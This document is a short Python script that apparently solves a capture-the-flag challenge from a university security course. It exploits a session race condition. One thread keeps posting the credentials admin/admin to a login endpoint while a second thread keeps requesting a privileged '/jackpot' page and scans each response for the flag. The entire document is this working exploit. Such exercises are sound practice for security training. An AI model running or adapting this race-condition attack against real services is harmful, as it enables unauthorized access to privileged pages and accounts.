import requests
import re
from threading import Thread, Event

URL = "http://mustard.stt.rnl.tecnico.ulisboa.pt:25652"

def login(session, flag):
    while not flag.is_set():
        session.post(f"{URL}/login", data={"username": "admin", "password": "admin"})

def jackpot(session, flag):
    while not flag.is_set():
        response = session.get(f"{URL}/jackpot")
        matches = re.findall(r"SSof{.*}", response.text)
        if matches:
            print(f"FLAG: {matches[0]}")
            flag.set()


session = requests.Session()
session.get(URL)

flag_event = Event()

login_thread = Thread(target=login, args=(session, flag_event))
jackpot_thread = Thread(target=jackpot, args=(session, flag_event))

login_thread.start()
jackpot_thread.start()

login_thread.join()
jackpot_thread.join()
